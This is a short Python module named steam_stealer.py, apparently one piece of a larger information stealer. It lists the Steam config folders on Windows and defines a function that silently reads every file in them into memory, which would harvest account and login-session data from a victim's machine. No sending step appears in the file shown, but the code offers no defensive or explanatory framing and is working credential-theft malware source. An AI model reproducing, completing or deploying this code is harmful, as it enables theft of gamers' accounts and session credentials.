# steam_stealer.py
import os, glob
from config import APPDATA, LOCAL

STEAM_PATHS = [
    os.path.join(LOCAL, "Steam", "config"),
    os.path.join(APPDATA, "Steam", "config"),
    r"C:\Program Files (x86)\Steam\config",
    r"C:\Program Files\Steam\config",
]

def collect_steam():
    out = {}
    for base in STEAM_PATHS:
        if os.path.isdir(base):
            for root, _, fns in os.walk(base):
                for fn in fns:
                    fp = os.path.join(root, fn)
                    rel = os.path.relpath(fp, base)
                    try:
                        out[rel] = open(fp, "rb").read()
                    except Exception:
                        pass
    return out
